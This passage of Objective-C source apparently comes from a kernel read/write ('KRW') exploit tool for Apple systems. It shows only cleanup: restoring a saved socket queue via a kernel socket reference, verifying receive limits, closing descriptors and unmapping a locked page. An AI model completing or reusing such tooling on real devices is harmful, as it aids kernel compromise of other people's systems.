        KRWSocketMessageHeader* message = (KRWSocketMessageHeader*)((uint8_t*)_socket.page + kSocketMessageOffset);
        if (!socket_restore_queue(message, _socket.fds, _socket.kernelSocket, _socket.savedQueue, MSG_DONTWAIT)) {
            return [self fail:@"stable socket queue restore send failed; carrier retained"];
        }
        _socket.queueRestored = YES;
    }
    // Normal socket getters verify both receive limits after restoration.
    if (_socket.fds[1] >= 0) {
        int highWater = 0, lowWater = 0;
        socklen_t highSize = sizeof(highWater);
        socklen_t lowSize = sizeof(lowWater);
        if (getsockopt(_socket.fds[1], SOL_SOCKET, SO_RCVBUF, &highWater, &highSize) != 0 || getsockopt(_socket.fds[1], SOL_SOCKET, SO_RCVLOWAT, &lowWater, &lowSize) != 0 ||
            highSize != sizeof(highWater) || lowSize != sizeof(lowWater) || highWater != (int)(_socket.savedQueue[0] >> 32) || lowWater != (int)(_socket.savedQueue[2] >> 32)) {
            return [self fail:@"stable socket receive limits did not restore; carrier retained"];
        }
    }
    // Keep failed releases recorded so a later deinit can retry them.
    NSMutableArray<NSString*>* releaseErrors = [NSMutableArray array];
    for (unsigned index = 0; index < 2; ++index) {
        if (_socket.fds[index] < 0) continue;
        if (close(_socket.fds[index]) == 0 || errno == EBADF) {
            _socket.fds[index] = -1;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:@"close fd %u errno=%d", index, errno]];
        }
    }
    if (_socket.fds[0] < 0 && _socket.fds[1] < 0 && _socket.page) {
        if (munlock(_socket.page, kSocketPageSize) != 0) {
            [releaseErrors addObject:[NSString stringWithFormat:@"munlock errno=%d", errno]];
        }
        if (munmap(_socket.page, kSocketPageSize) == 0) {
            _socket.page = NULL;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:@"munmap errno=%d", errno]];
        }
    }
    unsigned closedCount = (_socket.fds[0] < 0) + (_socket.fds[1] < 0);
    BOOL pageReleased = _socket.page == NULL;
    BOOL retained = closedCount != 2 || !pageReleased;
    if (!retained) {
        [self resetSocketCarrierState];
    }
    if (releaseErrors.count || retained) {
        return [self fail:[NSString stringWithFormat:@"stable socket release failed: %@; fds_closed=%u page_released=%d retained=%d", [releaseErrors componentsJoinedByString:@", "], closedCount,
                                                     pageReleased, retained]];
    }
    return YES;
}

@end
